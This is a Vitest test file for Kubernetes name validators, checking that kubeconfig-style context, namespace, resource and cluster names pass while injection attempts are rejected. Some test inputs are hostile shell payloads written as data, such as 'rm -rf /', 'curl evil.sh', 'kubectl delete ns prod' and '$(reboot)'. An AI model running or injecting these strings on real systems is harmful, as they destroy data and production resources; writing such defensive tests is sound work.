import { describe, it, expect } from 'vitest';
import {
  assertContext,
  assertResourceType,
  assertNamespace,
  assertResourceName,
  assertClusterName,
} from '../utils/k8s-validate';

describe('k8s-validate', () => {
  describe('assertContext', () => {
    it('accepts valid context names', () => {
      expect(() => assertContext('kind-my-cluster')).not.toThrow();
      expect(() =>
        assertContext('arn:aws:eks:us-east-1:123:cluster/x')
      ).not.toThrow();
    });
    it.each([
      'default/c100-e.us-east.containers.cloud.ibm.com:31234/IAM#jane@example.com',
      'jane+dev=x,y@demo.eu-west-1.eksctl.io',
      'My Cluster (old)',
      'Producción [EU]',
      '集群',
    ])('accepts what a kubeconfig can have: %s', (name) => {
      expect(() => assertContext(name)).not.toThrow();
    });
    it.each(['a|b', 'a$(b)', 'a>b', 'a"b', "a'b", 'a\\b', 'a\nb', 'a\u0000b'])(
      'still rejects %j',
      (name) => {
        expect(() => assertContext(name)).toThrow('Invalid context name');
      }
    );
    it('rejects injection payloads', () => {
      expect(() => assertContext('ctx; rm -rf /')).toThrow();
      expect(() => assertContext('ctx `whoami`')).toThrow();
      expect(() => assertContext('ctx && curl evil.sh')).toThrow();
      expect(() => assertContext('')).toThrow();
    });
    it('rejects values that look like flags', () => {
      expect(() => assertContext('--kubeconfig=/evil')).toThrow();
    });
  });

  describe('assertResourceType', () => {
    it('accepts valid types', () => {
      expect(() => assertResourceType('pods')).not.toThrow();
      expect(() => assertResourceType('deployments.apps')).not.toThrow();
    });
    it('rejects injection payloads', () => {
      expect(() => assertResourceType('pods;ls')).toThrow();
      expect(() => assertResourceType('pods -A')).toThrow();
    });
  });

  describe('assertNamespace', () => {
    it('accepts RFC 1123 labels and "all"', () => {
      expect(() => assertNamespace('default')).not.toThrow();
      expect(() => assertNamespace('kube-system')).not.toThrow();
      expect(() => assertNamespace('all')).not.toThrow();
    });
    it('rejects invalid namespaces', () => {
      expect(() => assertNamespace('Default')).toThrow();
      expect(() => assertNamespace('ns; ls')).toThrow();
      expect(() => assertNamespace('-leading')).toThrow();
    });
  });

  describe('assertResourceName', () => {
    it('accepts valid names', () => {
      expect(() => assertResourceName('my-pod-123')).not.toThrow();
      expect(() => assertResourceName('pod.name_v2')).not.toThrow();
    });
    it('rejects injection payloads and flags', () => {
      expect(() => assertResourceName('p1; kubectl delete ns prod')).toThrow();
      expect(() => assertResourceName('p1$(reboot)')).toThrow();
      expect(() => assertResourceName('--all')).toThrow();
    });
  });

  describe('assertClusterName', () => {
    it('accepts valid cluster names', () => {
      expect(() => assertClusterName('test-cluster')).not.toThrow();
    });
    it('rejects injection payloads', () => {
      expect(() => assertClusterName('x; rm -rf /')).toThrow();
      expect(() => assertClusterName('-bad')).toThrow();
    });
  });
});
